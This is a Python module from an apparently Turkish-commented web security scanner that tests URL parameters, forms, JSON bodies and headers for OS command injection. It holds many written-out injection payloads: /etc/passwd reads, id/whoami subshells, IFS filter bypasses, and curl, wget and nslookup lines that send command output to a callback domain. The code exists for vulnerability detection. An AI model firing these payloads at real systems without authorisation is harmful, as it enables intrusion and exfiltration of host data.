"""
websecure.scanners.cmdi
------------------------
OS Command Injection (CMDI) zafiyet taraması.

CMDi'nin tek kaynağı bu modüldür (pipeline'da kendi `cmdi` fazı);
sqli.py artık CMDi denemez.

Strateji:
  1. URL parametrelerine OS komut enjeksiyonu payload'ları enjekte et
  2. Yanıtta komut çıktısı desenleri ara (error-based + time-based)
  3. Paralel probe ile hızlı tarama, BaseScanner.run_parallel_probes()
"""
from __future__ import annotations

import logging
import re
import time
from typing import Any, Dict, List, Optional, Tuple
import urllib.parse
from urllib.parse import parse_qsl, urlparse, urlencode, urlunparse

import requests as _requests

from websecure.scanners.base import BaseScanner
from websecure.scanners.lfi import FILE_CONTENT_RX, param_reads_files
from websecure.core.payloads import load_external_payloads, substitute_oob
from websecure.core.utils.helpers import strip_reflections

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Payload ve detection tanımları
# ---------------------------------------------------------------------------

_CMDI_PAYLOADS_CORE: List[Tuple[str, str]] = [
    # (payload, technique) — canary + time tabanlı yüksek güvenilirlik
    ("; echo CMDI_UNIX_$(id)",             "unix_echo"),
    ("| echo CMDI_UNIX_$(id)",             "unix_pipe"),
    ("`echo CMDI_UNIX_$(whoami)`",         "unix_backtick"),
    ("$(echo CMDI_UNIX_$(id))",            "unix_subshell"),
    ("' ; echo CMDI_UNIX_$(id) #",         "unix_quote_escape"),
    ("\" ; echo CMDI_UNIX_$(id) #",        "unix_dquote_escape"),
    ("& echo CMDI_WIN_%USERNAME%",         "windows_amp"),
    ("| echo CMDI_WIN_%COMPUTERNAME%",     "windows_pipe"),
    ("; sleep 5",                          "unix_time"),
    ("| sleep 5",                          "unix_time_pipe"),
    ("& timeout /T 5 /NOBREAK",            "windows_time"),
    ("; cat /etc/passwd",                  "unix_file_read"),
    ("| cat /etc/passwd",                  "unix_file_read_pipe"),
    ("& type C:\\Windows\\win.ini",        "windows_file_read"),
]

def _load_cmdi_payloads() -> List[Tuple[str, str]]:
    """cmdi.txt wordlist'ini yükle, core listesiyle birleştir (dedup)."""
    seen = {p for p, _ in _CMDI_PAYLOADS_CORE}
    ext: List[Tuple[str, str]] = []
    # keep_oob_token: {{OOB}} import-time donar, send anında canlı OAST domain'iyle
    # çözülür (probe/_scan_forms içinde substitute_oob). Statik attacker.com imzası yok.
    for line in load_external_payloads("cmdi", keep_oob_token=True):
        if line and line not in seen:
            seen.add(line)
            # time-based payload'ları etiketle
            tag = "ext_time" if any(k in line for k in ("sleep", "timeout", "ping", "DELAY")) else "ext"
            ext.append((line, tag))
    return _CMDI_PAYLOADS_CORE + ext

_CMDI_PAYLOADS: List[Tuple[str, str]] = _load_cmdi_payloads()

_CMDI_SUCCESS_PATTERNS: List[Tuple[str, str]] = [
    (r"uid=\d+\(.*?\)\s+gid=\d+",          "Unix id output — command execution confirmed"),
    (r"root:.*:0:0:",                        "/etc/passwd read — LFI/CMDI confirmed"),
    (r"CMDI_UNIX_(?!\$\()\w",                 "Echo marker expanded — command injection confirmed"),
    (r"\[extensions\].*for 16\-bit app",    "Windows win.ini read — CMDI confirmed"),
    (r"CMDI_WIN_(?!%)\w",                     "Windows env variable expanded — CMDI confirmed"),
    (r"(?i)(cannot run program|execvp|/bin/sh|cmd\.exe)", "Shell execution error leak"),
]

MAX_WORKERS = 5
REQUEST_TIMEOUT = 12

# Engel/kısıtlama yanıtları: gecikme KANITI değildir. WAF 'sleep'li isteği 403'ler,
# oturum IP döndürüp yeniden dener; o süre komutun değil engelin süresidir.
_TIMING_BLOCK_STATUSES = frozenset({403, 406, 409, 419, 429, 503, 509})


def _response_seconds(resp, wall: float) -> Optional[float]:
    """Yanıtın kendi ağ süresi; engel yanıtında None.

    requests `elapsed` yalnız SON denemenin istek→başlık süresidir: oturumun
    ban→rotasyon→yeniden deneme döngüsü, hız sınırı uykusu ve eşzamanlılık
    kuyruğu ölçüme girmez (duvar saati bunları da sayıp sahte gecikme üretiyordu).
    """
    if int(getattr(resp, "status_code", 0) or 0) in _TIMING_BLOCK_STATUSES:
        return None
    try:
        secs = resp.elapsed.total_seconds()
        if isinstance(secs, (int, float)) and secs >= 0:
            return float(secs)
    except (AttributeError, TypeError) as _fix_e:
        logger.debug(f"[scanners.cmdi] {type(_fix_e).__name__}: {_fix_e!r}")
    return wall


def _timed_get(session, url: str, timeout: float) -> Optional[float]:
    """GET süresi; zaman aşımı → timeout; ağ hatası ya da engel yanıtı → None."""
    t_start = time.time()
    try:
        resp = session.get(url, timeout=timeout)
    except _requests.exceptions.Timeout:
        return timeout
    except _requests.exceptions.RequestException as _fix_e:
        logger.debug(f"[scanners.cmdi] {type(_fix_e).__name__}: {_fix_e!r}")
        return None
    return _response_seconds(resp, time.time() - t_start)


def _confirm_delay(elapsed_fn, slow_url: str, ctl_url: str, threshold: float,
                   margin: float, n: int = 3, min_hits: int = 2) -> bool:
    """Her turda payload'lı istek YAVAŞ, aynı uzunlukta zararsız kontrol HIZLI
    olmalı; min_hits tur tutarsa gecikme payload'a bağlıdır. Kontrolsüz tekrar,
    genel yavaş hedefte (juice-shop GC, Tor) sahte Critical üretiyordu."""
    hits = 0
    for _ in range(n):
        slow = elapsed_fn(slow_url, threshold + 8)
        if slow is None or slow <= threshold:
            continue
        fast = elapsed_fn(ctl_url, threshold + 8)
        if fast is not None and fast < threshold - margin:
            hits += 1
        if hits >= min_hits:
            return True
    return False


def _injected_urls(parsed, params: list, param_name: str,
                   payload: str) -> Tuple[str, str]:
    """(payload'lı URL, aynı uzunlukta zararsız kontrol URL'si)."""
    new_qs = [(p, v + payload if p == param_name else v) for p, v in params]
    ctl_qs = [(p, v + "x" * min(len(payload), 64) if p == param_name else v)
              for p, v in params]
    return (urlunparse(parsed._replace(query=urlencode(new_qs))),
            urlunparse(parsed._replace(query=urlencode(ctl_qs))))
TIME_DELTA = 3.0  # seconds above baseline to flag time-based

_EXEC_OUTPUT_RX = re.compile(r"uid=\d+\(|CMDI_UNIX_(?!\$\()\w|CMDI_WIN_(?!%)\w")


def _proves_execution(session, url: str, param: str, text: str) -> bool:
    """Eşleşen yanıt komut çalıştırmayı kanıtlıyor mu?

    Dosya-içeriği imzası, parametre düz dosya okuyorsa (LFI) kanıt sayılmaz —
    yanında gerçek komut çıktısı (uid=…, echo marker) yoksa.
    """
    if not FILE_CONTENT_RX.search(text):
        return True
    if _EXEC_OUTPUT_RX.search(FILE_CONTENT_RX.sub("", text)):
        return True
    return not param_reads_files(session, url, param)


# ---------------------------------------------------------------------------
# CmdiScanner
# ---------------------------------------------------------------------------

class CmdiScanner(BaseScanner):
    """
    OS Command Injection scanner.
    BaseScanner'dan türetilir — session, results, report_finding ve
    run_parallel_probes BaseScanner'dan gelir.

    FAZ 6.1: sqli.py'deki CMDI logic'i bu sınıfa taşındı.
    """

    name = "cmdi"
    phase = "offensive"

    def run(self, target: str, **kwargs) -> None:
        """BaseScanner interface — delegates to scan()."""
        urls = kwargs.get("urls") or [target]
        for url in urls:
            self.scan_url(url)

        # Form-field command injection — login/feedback/search FORM alanları.
        # Önceden CMDi yalnız URL query param'larını + onlardan TÜRETİLEN gövdeyi
        # test ediyordu; keşfedilen gerçek form alanları (host/cmd/comment) HİÇ
        # denenmiyordu. submit_form_variants ile form-encoded + JSON gönderir.
        forms = kwargs.get("forms") or []
        if forms:
            self._scan_forms(forms)

        # --- Adım 5: RCE chain — komut çıktısını raporla -----------------
        self._run_rce_chain(urls)

        # --- Advanced probers (OOB, time-based, filter bypass, separator) -
        ctx = kwargs.get("ctx") or self.results
        oast_domain = (ctx or {}).get("oast_domain") if isinstance(ctx, dict) else None
        for url in urls:
            CMDiOOBDNSProber(session=self.session, results=self.results, debug=self.debug).run(
                url, oast_domain=oast_domain
            )
            CMDiTimeBasedProber(session=self.session, results=self.results, debug=self.debug).run(url)
            CMDiFilterBypassProber(session=self.session, results=self.results, debug=self.debug).run(url)
            CMDiCommandSeparatorFuzzer(session=self.session, results=self.results, debug=self.debug).run(url)

    def _run_rce_chain(self, urls: List[str]) -> None:
        """
        Confirms CMDI findings with CMDIRCEChain — extracts real command output.
        Runs only on URLs that already produced a CMDI finding (optimization).
        """
        rce = CMDIRCEChain()
        confirmed_urls = {
            f.get("url", "")
            for f in (self.results or {}).get("offensive", [])
            if "Command Injection" in f.get("type", "")
        }
        # Sandwich-marker extractor — ham çıktıyı izole eder
        from websecure.core.evidence_extractor import CMDiEvidenceExtractor
        mk_extractor = CMDiEvidenceExtractor()

        for url in urls[:5]:
            if url not in confirmed_urls:
                continue
            parsed = urlparse(url)
            params = [p for p, _ in parse_qsl(parsed.query)]
            for param in params[:3]:
                # Önce sandwich-marker extractor'ı dene (daha kesin izolasyon)
                baseline_resp = self.fetch_baseline(url, timeout=10)
                baseline_text = (baseline_resp.text or "") if baseline_resp else ""
                mk_result = mk_extractor.extract(url, param, self.session, baseline_text)
                if mk_result:
                    _mk_summary = mk_extractor.format_summary(mk_result)
                    self.report_finding(
                        vuln_type="OS Command Injection — RCE Confirmed (Output Extracted)",
                        url=url,
                        param=param,
                        payload=mk_result["payload"],
                        severity="Critical",
                        evidence=(
                            f"Command '{mk_result['command']}' sandwich-marker output: "
                            f"{mk_result['raw_output'][:300]}"
                            + (f" | {_mk_summary}" if _mk_summary else "")
                        ),
                        rce_confirmed=True,
                        command=mk_result["command"],
                        extracted_data=mk_result,
                    )
                    continue
                # Fallback: klasik CMDIRCEChain
                result = rce.extract(url, param, self.session)
                if result:
                    self.report_finding(
                        vuln_type="OS Command Injection — RCE Confirmed (Output Extracted)",
                        url=url,
                        param=param,
                        payload=result["payload"],
                        severity="Critical",
                        evidence=(
                            f"Command '{result['command']}' output: "
                            f"{result['output_snippet'][:300]}"
                        ),
                        rce_confirmed=True,
                        command=result["command"],
                        extracted_data={
                            "command":      result["command"],
                            "raw_output":   result["output_snippet"],
                            "technique":    result.get("technique", ""),
                        },
                    )

    def scan_url(self, url: str) -> bool:
        """
        Bir URL'nin parametrelerini OS komut enjeksiyonuna karşı test eder.
        Returns True if a finding was reported, False otherwise.
        """
        parsed = urlparse(url)
        params = parse_qsl(parsed.query)
        if not params:
            return False

        logger.info(f"[CMDI] Scanning URL params: {url}")

        t0 = time.time()
        baseline_resp = self.fetch_baseline(url, timeout=10)
        if not baseline_resp:
            return False

        baseline_time = time.time() - t0
        baseline_text = baseline_resp.text or ""
        time_threshold = baseline_time + TIME_DELTA

        # Test ALL parameters — never stop at first hit (multi-param URLs may have
        # several injectable fields)
        found = False
        for param_name, p_val in params:
            # Context-aware routing: alanı sınıflandır ve komut enjeksiyonu için
            # İLGİSİZSE atla. CMDi bu haritada "rce" kategorisidir (analysis.py).
            # Örn. CSRF token (boş liste) veya saf redirect alanı → atla; bağlam
            # bilinmiyorsa GENERIC → "rce" listede olduğu için test edilir.
            if self._should_skip_param(param_name, "rce", p_val):
                logger.debug(f"[CMDI] '{param_name}' alanı komut enjeksiyonu için ilgisiz (context) — atlandı")
                continue
            if self._test_param(url, params, param_name, baseline_text, time_threshold):
                found = True
            # OOB/DNS detection for this parameter
            self._scan_oob_cmdi(url, params, param_name)

        # Additional injection surfaces
        self._scan_post_body(url, params, baseline_text)
        self._scan_json_body(url, params, baseline_text)
        self._scan_headers_cmdi(url, baseline_text)

        return found

    def _test_param(
        self,
        url: str,
        qs: list,
        param_name: str,
        baseline_text: str,
        time_threshold: float,
    ) -> bool:
        parsed = urlparse(url)

        def probe(args: Tuple[str, str]) -> Optional[Dict]:
            payload, technique = args
            payload = substitute_oob(payload, self._get_oast_domain())
            new_qs = [(p, v + payload if p == param_name else v) for p, v in qs]
            t_url = urlunparse(parsed._replace(query=urlencode(new_qs)))
            t0 = time.time()
            try:
                resp = self.session.get(t_url, timeout=REQUEST_TIMEOUT)
                elapsed = _response_seconds(resp, time.time() - t0)
            except _requests.exceptions.Timeout as exc:
                logger.debug(f"[CMDI] Probe timed out for {t_url}: {exc!r}")
                return None
            except _requests.exceptions.ConnectionError as exc:
                logger.debug(f"[CMDI] Probe connection error for {t_url}: {exc!r}")
                return None
            except _requests.exceptions.RequestException as exc:
                logger.warning(f"[CMDI] Probe request failed for {t_url}: {exc!r}")
                return None

            atk_text = strip_reflections(resp.text or "", payload)
            for pattern, description in _CMDI_SUCCESS_PATTERNS:
                if re.search(pattern, atk_text, re.I | re.S):
                    if not re.search(pattern, baseline_text, re.I | re.S):
                        if not _proves_execution(self.session, url, param_name, atk_text):
                            return None
                        return {
                            "vuln_type": "OS Command Injection",
                            "url": url,
                            "param": param_name,
                            "payload": payload,
                            "evidence": f"{description} (technique: {technique})",
                            # _proves_execution diferansiyel yürütme kanıtını geçti (O6a).
                            "confidence": "high",
                        }

            if "time" in technique and elapsed is not None and elapsed > time_threshold:
                # Cross-validate time-based: need 2/3 requests to confirm
                # BUG FIX: was 'params' (NameError) — correct variable is 'qs'
                if self._verify_time_based_cmdi(url, qs, param_name, payload, time_threshold):
                    return {
                        "vuln_type": "OS Command Injection (Time-Based)",
                        "url": url,
                        "param": param_name,
                        "payload": payload,
                        "evidence": (
                            f"Time-based cross-validated: {elapsed:.2f}s > {time_threshold:.2f}s"
                        ),
                    }
            return None

        # WAF varsa ayraç/komut payload'larını bypass varyantlarıyla genişlet
        # (etiket=teknik korunur); WAF yoksa no-op. {{OOB}}'li payload'lar atlanır.
        cmdi_payloads = self.waf_evade_tagged("cmdi", _CMDI_PAYLOADS)
        hits = self.run_parallel_probes(probe, cmdi_payloads, max_workers=MAX_WORKERS)
        for hit in hits:
            self.report_finding(severity="Critical", **hit)
        return bool(hits)

    def _verify_time_based_cmdi(
        self,
        url: str,
        qs: list,
        param_name: str,
        payload: str,
        time_threshold: float,
        n: int = 3,
        min_hits: int = 2,
    ) -> bool:
        """Payload n turda yavaş + zararsız kontrol hızlı olmalı (bkz. _confirm_delay)."""
        t_url, ctl_url = _injected_urls(urlparse(url), qs, param_name, payload)
        return _confirm_delay(self._elapsed, t_url, ctl_url, time_threshold,
                              TIME_DELTA / 2, n=n, min_hits=min_hits)

    def _elapsed(self, url: str, timeout: float) -> Optional[float]:
        return _timed_get(self.session, url, timeout)

    def _scan_forms(self, forms: List[Dict]) -> None:
        """
        OS command injection in discovered FORM fields (POST form-encoded + JSON).

        Reuses the same output-based detection as URL params: a _CMDI_SUCCESS_PATTERN
        (uid=0…, etc.) present in the attack response but NOT in the benign baseline.
        Bounded: output-based payloads only (time-based is unreliable per-field), top
        N payloads, dedup via report_finding.
        """
        skipped = {"submit", "button", "image", "reset", "file", "checkbox", "radio", "hidden"}
        payloads = [(p, t) for (p, t) in _CMDI_PAYLOADS if "time" not in str(t).lower()]
        payloads = (payloads or list(_CMDI_PAYLOADS))[:12]
        # {{OOB}} → canlı OAST domain (yoksa .invalid) — gönderim öncesi çöz
        _dom = self._get_oast_domain()
        payloads = [(substitute_oob(p, _dom), t) for (p, t) in payloads]
        for form in forms:
            if not isinstance(form, dict):
                continue
            action = form.get("action")
            method = (form.get("method") or "POST").upper()
            inputs = form.get("inputs") or []
            if not action or not inputs:
                continue
            fuzzable = [i for i in inputs
                        if str(i.get("type", "text")).lower() not in skipped and i.get("name")]
            if not fuzzable:
                continue
            base_data = {i["name"]: (i.get("value") or "test") for i in inputs if i.get("name")}
            _captured = form if form.get("source") == "spa_submit_capture" else None
            # Benign baseline across both content types (form + JSON).
            base_text = ""
            try:
                for _s, _r in self.submit_form_variants(action, base_data, method, timeout=REQUEST_TIMEOUT,
                                                       form=_captured):
                    if _r is not None:
                        try:
                            base_text += (_r.text or "")
                        except Exception:
                            pass
            except Exception:
                pass
            for inp in fuzzable:
                p_name = inp["name"]
                if self._should_skip_param(p_name, "rce", str(base_data.get(p_name, ""))):
                    continue
                reported = False
                for payload, technique in payloads:
                    if reported:
                        break
                    data = dict(base_data)
                    data[p_name] = str(base_data.get(p_name, "")) + payload
                    try:
                        responses = self.submit_form_variants(action, data, method, timeout=REQUEST_TIMEOUT,
                                                              form=_captured)
                    except Exception:
                        responses = []
                    for strat, r in responses:
                        if r is None:
                            continue
                        try:
                            atk = strip_reflections(r.text or "", payload)
                        except Exception:
                            continue
                        for pattern, description in _CMDI_SUCCESS_PATTERNS:
                            if re.search(pattern, atk, re.I | re.S) and not re.search(pattern, base_text, re.I | re.S):
                                self.report_finding(
                                    vuln_type="OS Command Injection (Form)",
                                    url=action,
                                    param=p_name,
                                    payload=payload,
                                    severity="Critical",
                                    evidence=f"{description} (form field, {strat}, technique={technique})",
                                )
                                reported = True
                                break
                        if reported:
                            break

    # ------------------------------------------------------------------
    # Additional injection surfaces
    # ------------------------------------------------------------------

    _CMDI_HEADERS = [
        "X-Forwarded-For", "X-Real-IP", "Referer",
        "User-Agent", "X-Original-URL", "X-Rewrite-URL",
    ]

    def _scan_post_body(
        self, url: str, params: list,
        baseline_text: str,
    ) -> None:
        """Inject CMDI payloads into POST form body."""
        base = {k: v for k, v in params}
        for key in list(base.keys()):
            for payload, technique in _CMDI_PAYLOADS_CORE:
                data = dict(base)
                data[key] = data[key] + payload
                try:
                    resp = self.session.post(url, data=data, timeout=REQUEST_TIMEOUT)
                except _requests.exceptions.RequestException:
                    continue
                text = strip_reflections(resp.text or "", payload)
                for pattern, desc in _CMDI_SUCCESS_PATTERNS:
                    if re.search(pattern, text, re.I | re.S) and not re.search(pattern, baseline_text, re.I | re.S):
                        self.report_finding(
                            vuln_type="OS Command Injection (POST Body)",
                            url=url, param=key, payload=payload, severity="Critical",
                            evidence=f"{desc} (POST body, technique: {technique})",
                        )
                        break

    def _scan_json_body(
        self, url: str, params: list,
        baseline_text: str,
    ) -> None:
        """Inject CMDI payloads into JSON body (REST API surface)."""
        base = {k: v for k, v in params}
        for key in list(base.keys()):
            for payload, _technique in _CMDI_PAYLOADS_CORE[:6]:  # top payloads only
                data = dict(base)
                data[key] = data[key] + payload
                try:
                    resp = self.session.post(
                        url, json=data,
                        headers={"Content-Type": "application/json"},
                        timeout=REQUEST_TIMEOUT,
                    )
                except _requests.exceptions.RequestException:
                    continue
                text = strip_reflections(resp.text or "", payload)
                for pattern, desc in _CMDI_SUCCESS_PATTERNS:
                    if re.search(pattern, text, re.I | re.S) and not re.search(pattern, baseline_text, re.I | re.S):
                        self.report_finding(
                            vuln_type="OS Command Injection (JSON Body)",
                            url=url, param=key, payload=payload, severity="Critical",
                            evidence=f"{desc} (JSON body)",
                        )
                        break

    def _scan_headers_cmdi(
        self, url: str,
        baseline_text: str,
    ) -> None:
        """Inject CMDI payloads into HTTP headers (X-Forwarded-For, Referer, User-Agent…)."""
        for header in self._CMDI_HEADERS:
            for payload, _technique in _CMDI_PAYLOADS_CORE[:8]:
                try:
                    resp = self.session.get(
                        url, headers={header: "127.0.0.1" + payload},
                        timeout=REQUEST_TIMEOUT,
                    )
                except _requests.exceptions.RequestException:
                    continue
                text = strip_reflections(resp.text or "", payload)
                for pattern, desc in _CMDI_SUCCESS_PATTERNS:
                    if re.search(pattern, text, re.I | re.S) and not re.search(pattern, baseline_text, re.I | re.S):
                        self.report_finding(
                            vuln_type="OS Command Injection (Header)",
                            url=url,
                            param=f"[Header] {header}",
                            payload=payload,
                            severity="Critical",
                            evidence=f"{desc} (header injection via {header})",
                        )
                        break

    def _get_oast_domain(self) -> Optional[str]:
        """Return OAST domain from global poller or results dict."""
        try:
            from websecure.core.oast import get_oast_poller as get_global_poller
            poller = get_global_poller()
            if poller:
                client = getattr(poller, "_client", None)
                cfg = getattr(client, "cfg", None)
                domain = getattr(cfg, "root_domain", None) or getattr(cfg, "dns_domain", None)
                if domain:
                    return domain
        except Exception as _fix_e:
            logger.debug(f"[scanners.cmdi] {type(_fix_e).__name__}: {_fix_e!r}")
        return (self.results or {}).get("oast_domain")

    def _scan_oob_cmdi(self, url: str, params: list, param_name: str) -> None:
        """
        OOB/DNS callback CMDI detection via interactsh.
        If no OAST domain is configured, silently skips.
        """
        domain = self._get_oast_domain()
        if not domain:
            logger.debug("[CMDi OOB] OAST domain not configured — skipping OOB probe for %s", url)
            return

        import random as _rnd, string as _str
        token = "".join(_rnd.choices(_str.ascii_lowercase, k=6))
        oob_payloads = [
            (f"; nslookup {token}.{domain}",                         "unix_nslookup"),
            (f"; curl -s http://{token}.{domain}/$(id|base64)",      "unix_curl_oob"),
            (f"& nslookup {token}.{domain}",                         "windows_nslookup"),
            (f"; ping -c 1 {token}.{domain}",                        "unix_ping"),
            (f"; wget -q http://{token}.{domain}/$(whoami)",          "unix_wget"),
        ]

        parsed = urlparse(url)
        for payload, _ in oob_payloads:
            new_qs = [(p, v + payload if p == param_name else v) for p, v in params]
            t_url = urlunparse(parsed._replace(query=urlencode(new_qs)))
            try:
                self.session.get(t_url, timeout=REQUEST_TIMEOUT)
            except Exception as _fix_e:
                logger.debug(f"[scanners.cmdi] {type(_fix_e).__name__}: {_fix_e!r}")

        # BUG FIX: The previous 10-second blocking poll was executed synchronously
        # for every parameter (e.g., 5 params = 50s of blocking sleep) and stalled
        # the entire scan. OOB callbacks are delivered asynchronously by the global
        # OAST poller — we don't need to block here. Do a single immediate check
        # (catches any pre-queued callbacks) and log the token for deferred tracking.
        try:
            from websecure.core.oast import get_oast_poller as get_global_poller
            poller = get_global_poller()
            if poller:
                for cb in list(getattr(poller, "_callbacks_received", [])):
                    if token in str(cb):
                        self.report_finding(
                            vuln_type="OS Command Injection (OOB/DNS)",
                            url=url,
                            param=param_name,
                            payload=f"DNS callback token={token}",
                            severity="Critical",
                            evidence=f"OOB DNS callback received: {str(cb)[:200]}",
                        )
                        return
        except Exception as _exc:
            logger.debug(f"[CMDi/OOB] Poller check failed: {_exc!r}")
        logger.info(
            f"[CMDi/OOB] Payloads sent for token={token} — "
            f"OAST poller will report any DNS callbacks asynchronously."
        )


# ---------------------------------------------------------------------------
# Advanced Probers — OOB/DNS, Time-Based, Filter Bypass, Separator Fuzz
# ---------------------------------------------------------------------------

class CMDiOOBDNSProber(BaseScanner):
    """
    OOB (Out-of-Band) DNS callback prober for blind CMDI detection.
    Uses an OAST domain when provided; falls back to a canary placeholder.
    Single Responsibility: DNS-callback injection only.
    """

    name = "cmdi_oob_dns"

    def run(self, target: str, **kwargs) -> None:
        import random as _rnd
        import string as _str

        oast_domain = kwargs.get("oast_domain") or (self.results or {}).get("oast_domain")
        # faz9 (kriter 10 + egress): OAST domain'i YOKKEN OOB DNS probe ETME. Kontrol
        # ETMEDİĞİMİZ bir callback alanına (eski kod `burpcollaborator.net`) körlemesine
        # nslookup/ping atmak (a) ASLA onaylanamaz — callback'i göremeyiz → 0 bulgu yolu,
        # (b) her param için boşuna 12 istek, (c) hedefin varlığını 3. tarafa sızdırır.
        # OAST varsa aşağıdaki yol callback-onaylı Critical raporlar.
        if not oast_domain:
            logger.debug(
                "[CMDiOOBDNSProber] OAST domain yok — OOB DNS atlandı (onaylanamaz + "
                "3.taraf sızıntısı/boşuna istek önleme). OAST/interactsh yapılandırın."
            )
            return
        canary_domain = oast_domain

        parsed = urlparse(target)
        params = parse_qsl(parsed.query)
        if not params:
            return

        for param_name, _ in params:
            token = "".join(_rnd.choices(_str.ascii_lowercase, k=6))
            probe_host = f"{token}.{canary_domain}"

            oob_payloads = [
                (f"; nslookup {probe_host}",          "unix_nslookup_semicolon"),
                (f"| nslookup {probe_host}",          "unix_nslookup_pipe"),
                (f"`nslookup {probe_host}`",           "unix_nslookup_backtick"),
                (f"$(nslookup {probe_host})",         "unix_nslookup_subshell"),
                (f"; ping -c 1 {probe_host}",         "unix_ping_semicolon"),
                (f"& ping -n 1 {probe_host}",         "windows_ping_amp"),
            ]

            for payload, _technique in oob_payloads:
                encoded_payload = urllib.parse.quote(payload, safe="")
                new_qs = [(p, v + payload if p == param_name else v) for p, v in params]
                t_url = urlunparse(parsed._replace(query=urlencode(new_qs)))
                try:
                    self.session.get(t_url, timeout=REQUEST_TIMEOUT)
                except Exception as _fix_e:
                    logger.debug(f"[scanners.cmdi] {type(_fix_e).__name__}: {_fix_e!r}")

                # Also try URL-encoded variant
                new_qs_enc = [(p, v + encoded_payload if p == param_name else v) for p, v in params]
                t_url_enc = urlunparse(parsed._replace(query=urlencode(new_qs_enc)))
                try:
                    self.session.get(t_url_enc, timeout=REQUEST_TIMEOUT)
                except Exception as _fix_e:
                    logger.debug(f"[scanners.cmdi] {type(_fix_e).__name__}: {_fix_e!r}")

            # Check OAST poller for immediate callback
            if oast_domain:
                try:
                    from websecure.core.oast import get_oast_poller as get_global_poller
                    poller = get_global_poller()
                    if poller:
                        for cb in list(getattr(poller, "_callbacks_received", [])):
                            if token in str(cb):
                                self.report_finding(
                                    vuln_type="OS Command Injection (OOB/DNS Confirmed)",
                                    url=target,
                                    param=param_name,
                                    payload=f"; nslookup {probe_host}",
                                    severity="Critical",
                                    evidence=(
                                        f"OOB DNS callback received for token={token}: "
                                        f"{str(cb)[:200]}"
                                    ),
                                )
                                return
                except Exception as exc:
                    logger.debug(f"[CMDiOOBDNSProber] OAST poller check failed: {exc!r}")

            # FP FIX: OOB tekniğinin TEK kanıtı gerçek DNS/HTTP callback'idir.
            # Doğrulanmamış OOB ASLA vuln olarak raporlanmaz: yalnız yukarıdaki
            # callback-onaylı yol raporlar; gecikmeli callback'leri global OAST
            # poller asenkron raporlar. (OAST yoksa fonksiyon zaten en başta
            # erken-return ile bu probe'u hiç çalıştırmaz.)
            logger.info(
                "[CMDiOOBDNSProber] OOB payloadları gönderildi (token=%s, host=%s) — "
                "onaylı DNS callback'leri OAST poller asenkron raporlayacak.",
                token, probe_host,
            )


class CMDiTimeBasedProber(BaseScanner):
    """
    Time-based blind CMDI prober.
    Measures baseline response time, then injects delay payloads and checks
    for significant response time increase. Cross-validates with multiple requests.
    Single Responsibility: time-based delay detection only.
    """

    name = "cmdi_time"
    _SLEEP_SECONDS = 7
    _THRESHOLD_EXTRA = 5.0  # seconds above baseline to flag
    _VERIFY_N = 3
    _VERIFY_MIN_HITS = 2

    _TIME_PAYLOADS: List[Tuple[str, str]] = [
        ("; sleep 7",                  "unix_sleep_semicolon"),
        ("| sleep 7",                  "unix_sleep_pipe"),
        ("$(sleep 7)",                 "unix_sleep_subshell"),
        ("& timeout /t 7",             "windows_timeout_amp"),
        ("; ping -c 7 127.0.0.1",      "unix_ping_loopback"),
    ]

    def run(self, target: str, **kwargs) -> None:
        parsed = urlparse(target)
        params = parse_qsl(parsed.query)
        if not params:
            return

        t0 = time.time()
        baseline_resp = self.fetch_baseline(target, timeout=15)
        if not baseline_resp:
            return
        baseline_time = time.time() - t0
        time_threshold = baseline_time + self._THRESHOLD_EXTRA

        for param_name, _ in params:
            for payload, technique in self._TIME_PAYLOADS:
                for encoded_payload in self._encoding_variants(payload):
                    new_qs = [(p, v + encoded_payload if p == param_name else v) for p, v in params]
                    t_url = urlunparse(parsed._replace(query=urlencode(new_qs)))
                    elapsed = self._elapsed(t_url, REQUEST_TIMEOUT + 10)
                    if elapsed is not None and elapsed > time_threshold:
                        # Cross-validate: repeat to rule out network jitter
                        if self._verify_time_based(
                            parsed, params, param_name, encoded_payload, time_threshold
                        ):
                            self.report_finding(
                                vuln_type="OS Command Injection (Time-Based Blind)",
                                url=target,
                                param=param_name,
                                payload=encoded_payload,
                                severity="Critical",
                                evidence=(
                                    f"Time-based confirmed: {elapsed:.2f}s elapsed "
                                    f"> threshold {time_threshold:.2f}s "
                                    f"(baseline={baseline_time:.2f}s, technique={technique})"
                                ),
                            )
                            break
                else:
                    continue
                break

    @staticmethod
    def _encoding_variants(payload: str) -> List[str]:
        """Return plain, URL-encoded, double-encoded, and EncodingChain variants."""
        encoded = urllib.parse.quote(payload, safe="")
        double_encoded = urllib.parse.quote(encoded, safe="")
        variants = [payload, encoded, double_encoded]
        # Augment with EncodingChain multi-layer variants from evasion module
        try:
            from websecure.core.evasion import encode_chain, encoding_variants as _ev
            variants.extend(_ev(payload, depth=2))
            # Also add a URL+HTML chain-encoded variant
            chain_enc = encode_chain(payload, ["url", "html"])
            if chain_enc not in variants:
                variants.append(chain_enc)
        except (ImportError, Exception) as _fix_e:
            logger.debug(f"[scanners.cmdi] {type(_fix_e).__name__}: {_fix_e!r}")
        # deduplicate while preserving order
        seen: set = set()
        unique: List[str] = []
        for v in variants:
            if v not in seen:
                seen.add(v)
                unique.append(v)
        return unique

    def _verify_time_based(
        self,
        parsed,
        params: list,
        param_name: str,
        payload: str,
        time_threshold: float,
    ) -> bool:
        """Her turda payload'lı istek YAVAŞ, aynı uzunlukta zararsız kontrol isteği HIZLI
        olmalı. Kontrolsüz tekrar, yük altındaki yavaş hedefte (juice-shop: GC baskısı,
        tüm istekler ~7sn) üç kez de "gecikme" görüp sahte Critical CMDi üretiyordu (O7b)."""
        t_url, ctl_url = _injected_urls(parsed, params, param_name, payload)
        return _confirm_delay(self._elapsed, t_url, ctl_url, time_threshold,
                              self._THRESHOLD_EXTRA / 2, n=self._VERIFY_N,
                              min_hits=self._VERIFY_MIN_HITS)

    def _elapsed(self, url: str, timeout: float) -> Optional[float]:
        """İsteğin süresi; zaman aşımı → timeout; ağ hatası/engel yanıtı → None."""
        return _timed_get(self.session, url, timeout)


class CMDiFilterBypassProber(BaseScanner):
    """
    CMDI filter/WAF bypass prober using IFS tricks, base64 decode,
    string concatenation, and command separator fuzzing.
    Single Responsibility: filter-bypass injection only.
    """

    name = "cmdi_filter_bypass"

    _BYPASS_PAYLOADS: List[Tuple[str, str]] = [
        # IFS-based space bypass
        ("cat${IFS}/etc/passwd",                   "ifs_curly"),
        ("cat$IFS/etc/passwd",                     "ifs_dollar"),
        ("cat${IFS}${IFS}/etc/passwd",             "ifs_double_curly"),
        # Env var tricks
        (";echo ${PATH}",                          "env_path"),
        (";echo ${HOME}",                          "env_home"),
        # Base64-decoded command execution
